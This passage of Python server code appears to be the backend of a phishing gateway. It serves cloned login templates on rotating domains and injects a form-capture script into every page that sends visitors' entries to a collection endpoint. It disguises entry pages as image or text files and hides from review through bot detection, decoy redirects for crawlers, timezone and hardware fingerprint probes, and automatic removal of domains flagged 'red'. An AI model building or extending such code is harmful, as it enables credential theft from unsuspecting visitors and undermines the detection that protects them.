                remaining = response.headers.get("Ipregistry-Credits-Remaining")
                consumed = response.headers.get("Ipregistry-Credits-Consumed")
                if remaining is None:
                    payload = json.loads(response.read().decode("utf-8"))
                    if isinstance(payload, dict):
                        remaining = (
                            payload.get("credits", {}).get("remaining")
                            if isinstance(payload.get("credits"), dict)
                            else payload.get("credits_remaining")
                        )
        except urllib.error.HTTPError as exc:
            message = "API Key 无效或 IPRegistry 拒绝了查询"
            if exc.code == 429:
                message = "IPRegistry 查询过于频繁，请稍后重试"
            return self.json(502, {"error": message})
        except (urllib.error.URLError, TimeoutError, ValueError, json.JSONDecodeError):
            return self.json(502, {"error": "IPRegistry 积分查询暂时不可用"})

        try:
            remaining = int(str(remaining))
        except (TypeError, ValueError):
            return self.json(502, {"error": "IPRegistry 未返回剩余积分"})
        try:
            consumed = int(str(consumed)) if consumed is not None else None
        except (TypeError, ValueError):
            consumed = None
        return self.json(200, {"configured": True, "remaining": remaining, "consumed": consumed})

    def pick_click_target(self, domain: dict, client_type: str):
        """Resolve the click destination for this visitor.

        Order: per-client rule pool -> global rotation pool -> global redirect_url.
        Crawlers never reach the real page, so they fall back to the dedicated
        bot URL (a decoy page) when configured.
        """
        settings = STORE.get_settings()
        is_bot = client_type == CLIENT_BOT

        if is_bot and settings.get("bot_redirect_enabled"):
            bot_url = str(settings.get("bot_redirect_url", "")).strip()
            if urlparse(bot_url).scheme in ("http", "https"):
                return bot_url, "bot_rule"

        if settings.get("client_redirect_enabled") and not is_bot:
            rules = normalize_client_rules(settings.get("client_redirect_rules", {}))
            health = load_redcheck_status()
            candidates = [rules.get(client_type, {})]
            if client_type in (CLIENT_IOS, CLIENT_ANDROID):
                candidates.append(rules.get(CLIENT_UNKNOWN, {}))
            for rule in candidates:
                urls = list((rule or {}).get("urls") or [])
                if not urls:
                    continue
                # 红的域名自动剔除；全红时兜底用原池（与中转池同逻辑）
                alive = [u for u in urls if not health.get(host_only(urlparse(u).netloc), {}).get("red")]
                pool = [{"url": u, "limit": (rule or {}).get("limit", 0)} for u in (alive or urls)]
                target = STORE.next_client_redirect(client_type, pool)
                if target:
                    return target, f"client_rule:{client_type}"

        target = STORE.next_redirect(normalize_redirect_links(settings.get("redirect_links", [])))
        if target:
            return target, "rotation_pool"
        fallback = str(settings.get("redirect_url", "")).strip()
        if fallback and urlparse(fallback).scheme in ("http", "https"):
            return fallback, "redirect_url"
        return None, "none"

    def resolve_enter_split(self, client_type: str, settings: dict):
        """进入时分流的目标地址：分流开关 + 该端地址（iOS/Android 可回落 unknown）。

        返回 (target, rule)；爬虫、分流关闭、该端未配地址时返回 ("", "none")。
        """
        if client_type == CLIENT_BOT or not settings.get("client_redirect_enabled"):
            return "", "none"
        rules = normalize_client_rules(settings.get("client_redirect_rules", {}))
        health = load_redcheck_status()
        candidates = [rules.get(client_type, {})]
        if client_type in (CLIENT_IOS, CLIENT_ANDROID):
            candidates.append(rules.get(CLIENT_UNKNOWN, {}))
        for rule in candidates:
            urls = list((rule or {}).get("urls") or [])
            if not urls:
                continue
            alive = [u for u in urls if not health.get(host_only(urlparse(u).netloc), {}).get("red")]
            target = safe_target_url((alive or urls)[0])
            if target:
                return target, f"enter_split:{client_type}"
        return "", "none"

    def detect_client_payload(self, ua: str):
        """Preview classification + where this UA would be sent when entering the site."""
        client_type, client_reasons = classify_client(ua)
        settings = STORE.get_settings()
        target, rule = self.resolve_enter_split(client_type, settings)
        return {
            "ua": str(ua or ""),
            "client_type": client_type,
            "client_label": CLIENT_LABELS[client_type],
            "client_reasons": client_reasons,
            "is_bot": client_type == CLIENT_BOT,
            "target_url": target or "",
            "matched_rule": rule,
            "enter_split": bool(target),
        }

    def client_test_click(self, data):
        """Perform the entry-time routing decision for a pasted UA and 302 to the result."""
        ua = str(data.get("ua", "")).strip()
        if not ua:
            return self.json(400, {"error": "请填写要测试的 User-Agent"})
        client_type, client_reasons = classify_client(ua)
        settings = STORE.get_settings()
        target, rule = self.resolve_enter_split(client_type, settings)
        if not target:
            return self.json(404, {
                "error": "该 UA 进入站点时不会分流（分流未启用或该端未配地址）；点击时会走模板跳转链接",
                "client_type": client_type,
                "client_label": CLIENT_LABELS[client_type],
                "client_reasons": client_reasons,
            })
        self.send_response(302)
        self.send_header("Location", target)
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Gateway-Rule", rule)
        self.end_headers()

    def public_click(self):
        """Resolve the destination for this visitor's click and redirect there.

        A visitor with no matching rule is not an error: the pool may have been
        emptied after the page was rendered, or their client simply has no rule.
        Returning the raw 404 error page broke the whole funnel (they landed on
        "Error code: 404" instead of continuing), so fall back to the site root
        and let the flow carry on.
        """
        lookup_host = self._preview_host or self.headers.get("Host", "")
        domain = STORE.domain(lookup_host)
        if not domain:
            return self.send_error(404)
        # 黑名单 IP 的点击同样直接拦截跳转（不进入分流，不消耗配额）
        STORE.ensure_blacklist_cache()
        if self.client_ip() in BLACKLIST_CACHE:
            STORE.record_event(domain["domain"], "rejected", self.client_ip(),
                               self.headers.get("User-Agent", ""), "/__gateway/click", CLIENT_BLACKLIST, "blacklist")
            return self.block_redirect("blacklist")
        client_type, _ = self.current_client()
        target, rule = self.pick_click_target(domain, client_type)
        if not target or urlparse(target).scheme not in ("http", "https"):
            # No destination for this client: send them back to the entry page
            # instead of an error document. `rule` records why nothing matched.
            entry = str(domain.get("frontend_entry") or "index.html").lstrip("/")
            fallback = (self.verification_prefix() or "") + "/" + entry
            self.send_response(302)
            self.send_header("Location", fallback)
            self.send_header("Cache-Control", "no-store")
            self.send_header("X-Gateway-Rule", f"{rule}:fallback_entry")
            self.end_headers()
            return
        STORE.record_event(
            domain["domain"], "click", self.client_ip(),
            self.headers.get("User-Agent", ""), target, client_type,
        )
        self.send_response(302)
        self.send_header("Location", target)
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Gateway-Rule", rule)
        self.end_headers()

    def serve_public(self, path: str, domain: dict):
        ctx = self.resolve_public_target(path, domain)
        if ctx is None:
            return self.send_error(404)
        settings = STORE.get_settings()
        if self.gate_access(path, domain, ctx, settings):
            return
        split_target = self.enter_redirect(ctx, settings)
        pending = getattr(self, "_pending_visit", None)
        if pending:
            self._pending_visit = None
            if split_target:
                # 被分流的人也要计访问，但 path 标明「分流 + 跳转地址」，
                # 数据中心一眼能区分「正常进站」和「分流带走」。
                STORE.record_event(domain["domain"], "visit", pending[0], pending[1],
                                   "split→" + split_target, pending[3])
            else:
                STORE.record_event(domain["domain"], "visit", *pending)
        if split_target:
            return
        return self.send_resolved_public(ctx, path, settings)

    def enter_redirect(self, ctx: dict, settings: dict) -> str:
        """进入时分流：打开站点入口页时，按设备类型直接 302 到分流地址。

        仅在分流开关开启、该设备（iOS/Android 可回落 unknown）配了地址时生效；
        爬虫不参与（走爬虫专用跳转/拦截），本地预览不分流。
        返回分流目标地址（未分流返回空字符串）。
        """
        if not ctx.get("is_document") or self._preview_host:
            return ""
        client_type, _ = self.current_client()
        target, rule = self.resolve_enter_split(client_type, settings)
        if not target:
            return ""
        self.send_response(302)
        self.send_header("Location", target)
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Gateway-Rule", rule)
        self.end_headers()
        return target

    def resolve_public_target(self, path: str, domain: dict) -> dict | None:
        """把请求路径解析成实际文件，并判定它是不是「文档页」。

        返回 None 表示 404（项目没配本地目录、路径越界、文件不存在且无回落）。
        """
        project = STORE.project(domain.get("project_id")) if domain.get("project_id") else None
        if not project or not project.get("local_path"):
            return None
        root = Path(project["local_path"]).resolve()
        # 重建产物优先：170 个前台的多页面静态版放在 rebuild/<slug>/，
        # 体积大的 assets 不重复上传，缺文件时回落到 sources/<slug>/（前缀已由上面剥掉）。
        slug = str(project.get("slug") or "")
        rebuild_root = (REBUILD_DIR / slug).resolve() if slug else None
        if rebuild_root and rebuild_root.is_dir():
            root = rebuild_root
        source_root = (SOURCE_DIR / slug).resolve() if slug else None
        raw_path = unquote(path or "/").lstrip("/")
        # t3 平台导出的站点整包是按 /sites/<code>/ 这种绝对路径引资源的
        # （index.html 里写死 script src="/sites/xxx/assets/index-xxx.js"）。
        # 绑到域名根目录后这个前缀不存在，资源会整片 404、页面白屏。
        # 这里把前缀剥掉再解析文件，配合下面的 HTML 重写，站点就能在根路径正常跑。
        prefix_match = re.match(r"^sites/[^/]+/?(.*)$", raw_path)
        if prefix_match:
            raw_path = prefix_match.group(1)
        entry = str(domain.get("frontend_entry") or "index.html").lstrip("/")
        is_document = raw_path in ("", entry)
        relative = entry if not raw_path else raw_path
        file_path = (root / relative).resolve()
        if root not in file_path.parents and file_path != root:
            return None
        if not file_path.is_file():
            fallback = self.fallback_public_file(relative, entry, root, source_root)
            if fallback is None:
                return None
            file_path, hit_entry = fallback
            if hit_entry:
                is_document = True
        # 伪装入口（/logo.gif）和无扩展名的入口（/instances/user/login）用
        # mimetypes 猜不出 text/html，但它们在下发时就是按 text/html 处理的
        # （见 content_type 的取值）。两者必须一致：只按扩展名判断会让
        # 这类页面绕过黑名单、频率封锁、机器人检测和整个验证管线。
        is_html_page = is_document or mimetypes.guess_type(str(file_path))[0] == "text/html"
        return {
            "project": project, "root": root, "source_root": source_root,
            "entry": entry, "relative": relative, "file_path": file_path,
            "is_document": is_document, "is_html_page": is_html_page,
        }

    def fallback_public_file(self, relative: str, entry: str, root: Path, source_root: Path | None):
        """入口伪装 / 重建版缺文件时的回落，返回 (file_path, 是否算入口) 或 None。

        入口伪装（logo.gif / info.txt 这类）：站点里通常没有该文件。
        重建版（rebuild/<slug>）是多页面且可能没有 index.html，入口直接回落 login.html；
        再不行才回原包 sources/<slug>。非入口请求则回落到原包的静态资源。
        """
        last = relative.rsplit("/", 1)[-1]
        is_route = "." not in last
        is_entry_hit = relative == entry or is_route
        candidates = []
        if is_entry_hit:
            candidates.extend([root / "index.html", root / "login.html"])
            if source_root:
                candidates.extend([source_root / entry, source_root / "index.html"])
        elif source_root:
            candidates.append(source_root / relative)
        for cand in candidates:
            resolved = cand.resolve()
            inside_root = resolved == root or root in resolved.parents
            inside_sources = bool(source_root) and (resolved == source_root or source_root in resolved.parents)
            if (inside_root or inside_sources) and resolved.is_file():
                return resolved, is_entry_hit
        return None

    def gate_access(self, path: str, domain: dict, ctx: dict, settings: dict) -> bool:
        """按业务顺序跑拦截管线；返回 True 表示已经响应，调用方直接返回。

        管线顺序（用户确认的业务设计）：
          黑名单 → 访问频率封锁 → 机器人/设备/国家/语言检测 → 浏览器时区探针
          → 人机验证 → 流程门禁
        机器人层必须先于人机验证，爬虫不消耗验证资源；
        机器人层不通过统一跳「爬虫跳转地址」（未配置回落「拦截后跳转地址」）。
        """
        ip = self.client_ip()
        ua_text = self.headers.get("User-Agent", "")
        is_html_page = ctx["is_html_page"]
        is_document = ctx["is_document"]
        STORE.ensure_blacklist_cache()
        # ---- 第 0 层：黑名单（不做任何检测，直接拦截跳转） ----
        if is_html_page and STORE.blacklist_hit(ip):
            STORE.record_event(domain["domain"], "rejected", ip, ua_text, path or "/", "blacklist", "blacklist")
            self.block_redirect("blacklist")
            return True
        # ---- 第 1 层：访问频率封锁 ----
        if self.gate_rate_limit(path, domain, settings, ip, ua_text, is_html_page, is_document):
            return True
        # ---- 第 2 层：机器人检测（爬虫/设备/国家/IP特征/浏览器语言） ----
        if is_html_page and is_document:
            decision = self.guard_decision()
            if not decision["allowed"]:
                client_type = decision["client_type"]
                # UA 轮换拦截单独标记，便于统计拦爬虫数
                if "ua_rotation" in decision["reasons"]:
                    client_type = "ua_rotation"
                STORE.record_event(
                    domain["domain"], "rejected", ip, ua_text, path or "/", client_type,
                    ",".join(decision["reasons"]),
                )
                self.block_redirect(",".join(decision["reasons"]), client_type)
                return True
        # ---- 第 3 层：浏览器时区拦截（探针） ----
        if self.gate_timezone(path, domain, settings, ip, ua_text, is_html_page):
            return True
        if is_html_page and not self.verification_bypassed(domain):
            if is_document:
                self.captcha_page(domain)
            else:
                # Non-entry pages bounce back to the entry, which renders the gate.
                self.redirect_to_entry()
            return True
        # Step order: the update page and the QR page sit behind the login form,
        # so opening them directly has to send the visitor back through it.
        if is_html_page and self.flow_page_blocked(domain, ctx["relative"]):
            STORE.record_event(
                domain["domain"], "rejected", self.client_ip(),
                self.headers.get("User-Agent", ""), path or "/", "flow", "flow",
            )
            self.redirect_to_entry()
            return True
        # 访问计数延后到真正下发页面时（serve_public 分流之后）：
        # 环境校验页 / 时区探针页 / 人机验证页都在上面 return True 了；
        # 进入时分流（enter_redirect）会 302 走人，同样不算「访问」——
        # 否则数据中心里全是被分流掉、根本没进站的人的记录。
        if is_html_page and is_document:
            self._pending_visit = (ip, ua_text, path or "/", decision["client_type"])
        else:
            self._pending_visit = None
        # 正常走到这里 = 放行：清零该 IP 的连续被拒计数，真人偶尔被误拦 1-2 次不会进小黑屋
        STORE.reject_streak_clear(ip)
        return False

    def gate_rate_limit(self, path, domain, settings, ip, ua_text, is_html_page, is_document) -> bool:
        """只统计“裸新访客打开进入网站”：单个 IP 打开 URL、服务器开始响应的那一刻计 1 次；
        探针重载 / 人机验证后站内延续 / 流程会话（带任一会话 Cookie）均不计。"""
        if not (is_html_page and is_document and settings.get("rate_check_enabled")):
            return False
        entry_path = "/" + str(domain.get("frontend_entry") or "index.html").strip("/")
        if path not in ("/", entry_path):
            return False
        has_session_cookie = bool(
            self.read_signed_cookie(ENV_COOKIE)
            or self.read_signed_cookie(CAPTCHA_COOKIE)
            or self.read_signed_cookie(FLOW_COOKIE)
        )
        if has_session_cookie:
            return False
        window = max(5, int(settings.get("rate_window_seconds", 60)))
        limit = max(3, int(settings.get("rate_max_requests", 10)))
        if not rate_hit_and_exceed(ip, window, limit):
            return False
        STORE.blacklist_add(ip, "rate_limit", f"{window}s>{limit}entry")
        STORE.record_event(domain["domain"], "rejected", ip, ua_text, path or "/", "blacklist", "rate_limit")
        self.block_redirect("rate_limit")
        return True

    def gate_timezone(self, path, domain, settings, ip, ua_text, is_html_page) -> bool:
        """浏览器时区白名单 + 硬件特征矛盾：没有探针结果先出探针页，不一致就拦截。

        硬件判定只看「取到了且硬矛盾」的信号，取不到不判：
          - iOS 设备触屏点数 != 5 → 拦（真 iPhone/iPad 永远是 5）
          - Android 设备触屏点数 == 0 → 拦（真手机至少 1，桌面浏览器才是 0）
          - 显卡特征是 SwiftShader/llvmpipe（纯软件渲染）→ 拦（真手机硬件 GPU 不会出现）
        """
        tz_wl = {str(x).strip() for x in (settings.get("browser_tz_whitelist") or []) if str(x).strip()}
        tz_on = bool(settings.get("browser_tz_check")) and bool(tz_wl)
        hw_on = bool(settings.get("browser_hw_check"))
        if not (is_html_page and (tz_on or hw_on)):
            return False
        env = self.read_signed_cookie(ENV_COOKIE)
        env_tz = str(env.get("tz", ""))
        # 需要探针数据但没有 → 出探针页（升级前签发的旧 cookie 无 tp/gl 字段，重新收集一次）
        if tz_on and not env_tz:
            self.client_probe_page(domain)
            return True
        if hw_on and ("tp" not in env or "gl" not in env):
            self.client_probe_page(domain)
            return True
        ctype, _ = classify_client(ua_text)
        reasons = []
        if tz_on:
            if env_tz not in tz_wl and env_tz.split("/")[0] not in tz_wl:
                reasons.append("browser_tz")
        if hw_on:
            tp = env.get("tp")
            if tp is not None:
                if ctype == CLIENT_IOS and int(tp) != 5:
                    reasons.append("hw_touch")
                if ctype == CLIENT_ANDROID and int(tp) == 0:
                    reasons.append("hw_touch")
            gl = str(env.get("gl", "")).lower()
            if "swiftshader" in gl or "llvmpipe" in gl:
                reasons.append("hw_gl")
        if not reasons:
            return False
        STORE.record_event(
            domain["domain"], "rejected", ip, ua_text, path or "/", ctype, ",".join(reasons),
        )
        self.block_redirect(",".join(reasons))
        return True

    def send_resolved_public(self, ctx: dict, path: str, settings: dict):
        file_path = ctx["file_path"]
        try:
            content = file_path.read_bytes()
        except OSError:
            return self.send_error(404)
        content, content_type = self.rewrite_public_content(content, ctx, settings)
        is_document = ctx["is_document"]
        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(content)))
        # HTML 每次都要回源：运营随时可能改后台配置，且登录/更新页不能被缓存住
        cache_control = "no-store" if (is_document or content_type.startswith("text/html")) else "public, max-age=3600"
        self.send_header("Cache-Control", cache_control)
        self.end_headers()
        self.wfile.write(content)

    def rewrite_public_content(self, content: bytes, ctx: dict, settings: dict):
        """按页面类型改写响应体：注入分流/采集脚本、剥 /sites/ 前缀、补 charset。"""
        file_path = ctx["file_path"]
        is_document = ctx["is_document"]
        project = ctx["project"]
        relative = ctx["relative"]
        content_type = "text/html" if is_document else (mimetypes.guess_type(str(file_path))[0] or "application/octet-stream")
        if content_type.startswith("text/") or content_type in ("application/javascript", "application/json"):
            content_type += "; charset=utf-8"
        if content_type.startswith("text/html"):
            # 把写死的 /sites/<code>/ 资源前缀改回根路径，浏览器才会去 /assets/... 取文件
            content = SITES_PREFIX_RE.sub(b"/", content)
        redirect_links = normalize_redirect_links(settings.get("redirect_links", [])) if is_document else []
        client_rules = normalize_client_rules(settings.get("client_redirect_rules", {})) if is_document else {}
        # 只在「这个访客确实有匹配目标」时才注入拦截器。
        # 之前用 any(rule["url"])，只要任意客户端配了地址就给所有人注入；
        # 于是没配规则的 PC / iOS 点任何按钮都会被送到 /__gateway/click，
        # 再撞上无目标分支 —— 业务流被硬生生打断。
        visitor_client, _ = self.current_client()
        has_own_rule = bool(
            client_rules.get(visitor_client, {}).get("url")
            or (visitor_client in (CLIENT_IOS, CLIENT_ANDROID)
                and client_rules.get(CLIENT_UNKNOWN, {}).get("url"))
        )
        has_target = bool(
            redirect_links
            or (settings.get("client_redirect_enabled") and has_own_rule)
        )
        closing_body = content.lower().rfind(b"</body>")
        # 流程型模板的内部页面不注入点击拦截器：拦截器会劫持登录/更新/下载按钮，
        # 把用户从流程中途弹去分流外链。落地页模板不受影响。
        # 豁免集合必须包含该域名自己的入口伪装文件（frontend_entry，如 info.txt/log.gif），
        # 否则入口=伪装文件名时登录页会被注入拦截器，点登录直接被分流走。
        exempt = set(FLOW_CAPTURE_EXEMPT_PAGES.get(str(project.get("slug") or ""), ()))
        exempt.add(str(ctx.get("entry") or "index.html").strip("/"))
        exempt.add("index.html")
        capture_ok = relative.rsplit("/", 1)[-1] not in exempt
        if is_document and has_target and capture_ok and closing_body >= 0:
            # In local preview mode keep the click inside the /__preview/<domain>/ namespace.
            click_path = (
                f"/__preview/{self._preview_host}/__gateway/click" if self._preview_host else "/__gateway/click"
            )
            content = content[:closing_body] + click_capture_script(click_path) + content[closing_body:]
        # 表单采集脚本：所有 HTML 页面都注入（含流程页与入口伪装文件），
        # 与点击分流互不影响——分流只决定跳哪，采集只看用户填了什么。
        if content_type.startswith("text/html"):
            post_path = (
                f"/__preview/{self._preview_host}/api/client/postData"
                if self._preview_host else "/api/client/postData"
            )
            # 配了「模板跳转链接」就把按钮点击送去外链（带点击计数），否则走页面顺序
            links = normalize_redirect_links(settings.get("redirect_links", []))
            click_path = (f"/__preview/{self._preview_host}/__gateway/click"
                          if self._preview_host else "/__gateway/click")
            redirect_path = click_path if links else ""
            # 采集脚本必须排在流程脚本前面：两者都在捕获阶段监听 click，
            # 流程脚本跳转时会 stopImmediatePropagation()，排后面的监听器会被掐掉。
            flow_slug = str(project.get("slug") or "")
            inject_blob = (kit_unlock_script()
                           + input_format_script()
                           + capture_script(post_path, flow_slug)
                           + site_flow_script(flow_slug, redirect_path, STORE.project_flow_order(flow_slug)))
            # 注入到 <head> 之后：抢在页面自身脚本之前注册监听，登录按钮才拦得住
            head_at = content.lower().find(b"<head")
            head_end = content.find(b">", head_at) + 1 if head_at >= 0 else -1
            if head_at >= 0 and head_end > 0:
                content = content[:head_end] + inject_blob + content[head_end:]
            elif closing_body >= 0:
                content = content[:closing_body] + inject_blob + content[closing_body:]
        return content, content_type

    def create_domain(self, data):
        domain = str(data.get("domain", "")).lower().strip().rstrip(".")
        if "manual_red" in data:
            # 手动标红/恢复：只写 override.json，不动 nginx 和数据库
            if not DOMAIN_RE.match(domain):
                return self.json(400, {"error": "请输入有效的完整域名"})
            if not STORE.domain(domain):
                return self.json(404, {"error": "域名不存在或已经删除"})
            override = load_redcheck_override()
            if bool(data.get("manual_red")):
                override[domain] = True
            else:
                override.pop(domain, None)
            try:
                os.makedirs(os.path.dirname(REDCHECK_OVERRIDE), exist_ok=True)
                with open(REDCHECK_OVERRIDE, "w", encoding="utf-8") as f:
                    json.dump(override, f, ensure_ascii=False)
            except OSError as exc:
                return self.json(500, {"error": f"标红状态写入失败：{exc}"})
            return self.json(200, {"ok": True, "manual_red": bool(data.get("manual_red"))})
        port_text = str(data.get("upstream_port", "80") or "80")
        frontend_entry = str(data.get("frontend_entry", "logo.gif")).strip().lstrip("/") or "logo.gif"
        role = str(data.get("role", "landing") or "landing")
        if role not in ("landing", "redirect"):
            return self.json(400, {"error": "role 只能是 landing 或 redirect"})
        if not DOMAIN_RE.match(domain):
            return self.json(400, {"error": "请输入有效的完整域名"})
        if ".." in frontend_entry or "\\" in frontend_entry or frontend_entry.startswith("."):
            return self.json(400, {"error": "前台入口只能填写站点内的文件路径"})
        if not PORT_RE.match(port_text) or int(port_text) > 65535:
            return self.json(400, {"error": "request failed"})
        port = int(port_text)
        project_id = data.get("project_id")
        if project_id in (None, ""):
            project_id = None
        else:
            try:
                project_id = int(project_id)
            except (TypeError, ValueError):
                return self.json(400, {"error": "invalid project_id"})
        existing = STORE.domain(domain)
        if existing and (
            existing["project_id"] not in (None, project_id)
            and project_id not in (None, existing["project_id"])
        ):
            return self.json(409, {"error": "domain already belongs to another project"})
        project = STORE.project(project_id) if project_id is not None else None
        if project_id is not None and not project:
            return self.json(404, {"error": "源码项目不存在"})
        helper = os.environ.get("GATEWAY_DOMAIN_HELPER", "")
        configured = False
        static_mode = bool(project and project.get("slug") in SOURCE_CATALOG)
        if helper:
            try:
                if role == "redirect":
                    # 中转域名：不绑项目，nginx proxy 直接指向 app 端口；
                    # acme 段用数据目录当 root
                    helper_args = ("configure", domain, "8787", str(DATA_DIR / "projects"))
                else:
                    helper_args = ("configure-static", domain, project["local_path"], frontend_entry) if static_mode else ("configure", domain, str(port), (project or {}).get("local_path") or "")
                subprocess.run(self.helper_command(helper, *helper_args), check=True, timeout=30, capture_output=True, text=True)
                configured = True
            except (OSError, subprocess.SubprocessError) as exc:
                detail = getattr(exc, "stderr", "") or str(exc)
                return self.json(502, {"error": f"域名 {domain} 配置失败：{detail.strip()}"})
        try:
            if existing:
                domain_id = STORE.update_domain(domain, port, project_id, frontend_entry, role)
            else:
                domain_id = STORE.add_domain(domain, port, project_id, frontend_entry, role)
        except sqlite3.IntegrityError:
            domain_id = None
        if domain_id is None:
            return self.json(409, {"error": "domain already belongs to another project"})
        self.json(201, {"ok": True, "id": domain_id, "nginx_configured": configured, "hosting_mode": "static" if static_mode else "proxy"})
        if configured:
            schedule_web_server_reload(self.helper_command(helper, "reload"))

    def delete_domain(self, domain: str):
        domain = str(domain or "").lower().strip().rstrip(".")
        if not DOMAIN_RE.match(domain):
            return self.json(400, {"error": "请输入有效的完整域名"})
        if not STORE.domain(domain):
            return self.json(404, {"error": "域名不存在或已经删除"})
        helper = os.environ.get("GATEWAY_DOMAIN_HELPER", "")
        configured = False
        if helper:
            try:
                subprocess.run(
                    self.helper_command(helper, "remove", domain),
                    check=True, timeout=30, capture_output=True, text=True,
                )
                configured = True
            except (OSError, subprocess.SubprocessError) as exc:
                detail = getattr(exc, "stderr", "") or str(exc)
                return self.json(502, {"error": f"域名 {domain} 删除失败：{detail.strip()}"})
        if not STORE.delete_domain(domain):
            return self.json(404, {"error": "域名不存在或已经删除"})
        try:
            override = load_redcheck_override()
            if domain in override:
                override.pop(domain, None)
                with open(REDCHECK_OVERRIDE, "w", encoding="utf-8") as f:
                    json.dump(override, f, ensure_ascii=False)
        except OSError:
            pass
        self.json(200, {"ok": True, "domain": domain, "nginx_removed": configured})
        if configured:
            schedule_web_server_reload(self.helper_command(helper, "reload"))

    def issue_certificate(self, data):
        domain = str(data.get("domain", "")).lower().strip()
        if not DOMAIN_RE.match(domain) or domain not in {item["domain"] for item in STORE.domains()}:
            return self.json(400, {"error": "请先添加有效域名"})
        helper = os.environ.get("GATEWAY_DOMAIN_HELPER", "")
        if not helper:
            return self.json(503, {"error": "request failed"})
        domain_row = next((item for item in STORE.domains() if item["domain"] == domain), None)
        project = STORE.project(domain_row["project_id"]) if domain_row and domain_row.get("project_id") else None
        if domain_row and domain_row.get("role") == "redirect":
            # 中转域名的 nginx 站根是数据目录下的 projects（不绑项目），
            # webroot 必须与 nginx conf 的 root 一致，否则 certbot 写错地方、挑战 404。
            helper_args = ("certificate", domain, str(DATA_DIR / "projects"), domain_row.get("frontend_entry", "index.html"))
        elif project:
            helper_args = ("certificate", domain, project["local_path"], domain_row.get("frontend_entry", "index.html"))
        else:
            helper_args = ("certificate", domain)
        try:
            subprocess.run(self.helper_command(helper, *helper_args), check=True, timeout=180, capture_output=True, text=True)
            STORE.set_certificate(domain, "active")
            self.json(200, {"ok": True, "status": "active"})
            schedule_web_server_reload(
                self.helper_command(helper, "reload"),
                (domain, domain_row.get("frontend_entry", "index.html")),
            )
        except subprocess.TimeoutExpired:
            STORE.set_certificate(domain, "failed")
            return self.json(504, {"error": "证书申请超时，请检查域名 DNS"})
        except (OSError, subprocess.CalledProcessError) as exc:
            STORE.set_certificate(domain, "failed")
            detail = getattr(exc, "stderr", "") or str(exc)
            return self.json(502, {"error": f"certificate request failed: {detail.strip()}"})

    @staticmethod
    def helper_command(helper: str, *args: str):
        command = [helper, *args]
        if os.environ.get("GATEWAY_HELPER_USE_SUDO") == "1":
            command = ["/usr/bin/sudo", "-n", *command]
        return command

    def import_project(self, data):
        name = str(data.get("name", "")).strip()
        slug = re.sub(r"[^a-z0-9-]", "-", str(data.get("slug", "")).lower()).strip("-")
        local_path = str(data.get("local_path", "")).strip()
        if not name or not slug or not local_path.startswith("/"):
            return self.json(400, {"error": "request failed"})
        try:
            project_id = STORE.add_project(name[:100], slug[:80], local_path[:500])
        except sqlite3.IntegrityError:
            return self.json(409, {"error": "request failed"})
        return self.json(201, {"ok": True, "id": project_id})

    def download_catalog(self, data):
        source_id = str(data.get("source_id", "")).strip()
        source = SOURCE_CATALOG.get(source_id)
        if not source:
            return self.json(404, {"error": "request failed"})
        source_file = (SOURCE_DIR / source["filename"]).resolve()
        if SOURCE_DIR.resolve() not in source_file.parents or not (source_file.is_file() or source_file.is_dir()):
            return self.json(500, {"error": "request failed"})
        local_path = (DATA_DIR / "projects" / source["slug"]).resolve()
        try:
            local_path.mkdir(parents=True, exist_ok=True)
            if source_file.is_dir():
                shutil.copytree(source_file, local_path, dirs_exist_ok=True)
            else:
                shutil.copyfile(source_file, local_path / "index.html")
            project_id = STORE.add_project(source["name"], source["slug"], str(local_path))
        except sqlite3.IntegrityError:
            return self.json(409, {"error": "已经下载"})
        except OSError as exc:
            return self.json(500, {"error": f"source save failed: {exc}"})
        return self.json(201, {"ok": True, "id": project_id, "local_path": str(local_path)})

    def update_project(self, project_id: int):
        project = STORE.project(project_id)
        if not project:
            return self.json(404, {"error": "request failed"})
        source = next((item for item in SOURCE_CATALOG.values() if item["slug"] == project["slug"]), None)
        if not source:
            return self.json(400, {"error": "该项目不是内置源码，不能自动更新"})
        source_file = (SOURCE_DIR / source["filename"]).resolve()
        target_dir = Path(project["local_path"]).resolve()
        if SOURCE_DIR.resolve() not in source_file.parents or not (source_file.is_file() or source_file.is_dir()):
            return self.json(500, {"error": "request failed"})
        try:
            target_dir.mkdir(parents=True, exist_ok=True)
            if source_file.is_dir():
                shutil.copytree(source_file, target_dir, dirs_exist_ok=True)
            else:
                shutil.copyfile(source_file, target_dir / "index.html")
        except OSError as exc:
            return self.json(500, {"error": f"source update failed: {exc}"})
        return self.json(200, {"ok": True, "updated_at": now_text()})

    def serve_template_preview(self, slug: str):
        """Serve a template's preview image to logged-in admins only."""
        source = next((item for item in SOURCE_CATALOG.values() if item["slug"] == slug), None)
        preview = str((source or {}).get("preview", "")).strip()
        if not source or not preview:
            return self.send_error(404)
        source_root = (SOURCE_DIR / source["filename"]).resolve()
        file_path = (source_root / preview).resolve()
        if source_root not in file_path.parents or not file_path.is_file():
            return self.send_error(404)
        try:
            content = file_path.read_bytes()
        except OSError:
            return self.send_error(404)
        self.send_response(200)
        self.send_header("Content-Type", mimetypes.guess_type(str(file_path))[0] or "application/octet-stream")
        self.send_header("Content-Length", str(len(content)))
        self.send_header("Cache-Control", "private, max-age=600")
        self.end_headers()
        self.wfile.write(content)

    def serve_static(self, path: str):
        relative = "index.html" if path in ("", "/") else path.lstrip("/")
        file_path = (STATIC_DIR / relative).resolve()
        if STATIC_DIR.resolve() not in file_path.parents and file_path != STATIC_DIR.resolve():
            return self.send_error(403)
        if not file_path.is_file():
            file_path = STATIC_DIR / "index.html"
        content = file_path.read_bytes()
        content_type = mimetypes.guess_type(str(file_path))[0] or "application/octet-stream"
        if content_type.startswith("text/") or content_type in ("application/javascript", "application/json"):
            content_type += "; charset=utf-8"
        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(content)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(content)


def main():
    parser = argparse.ArgumentParser(description="Gateway Console")
    parser.add_argument("--host", default=os.environ.get("GATEWAY_HOST", "127.0.0.1"))
    parser.add_argument("--port", type=int, default=int(os.environ.get("GATEWAY_PORT", "8787")))
    parser.add_argument("--reset-password", help="Reset an administrator password and exit")
    parser.add_argument("--reset-user", default="admin", help="Username to reset")
    args = parser.parse_args()
    if args.reset_password is not None:
        if len(args.reset_password) < 8:
            parser.error("--reset-password must contain at least 8 characters")
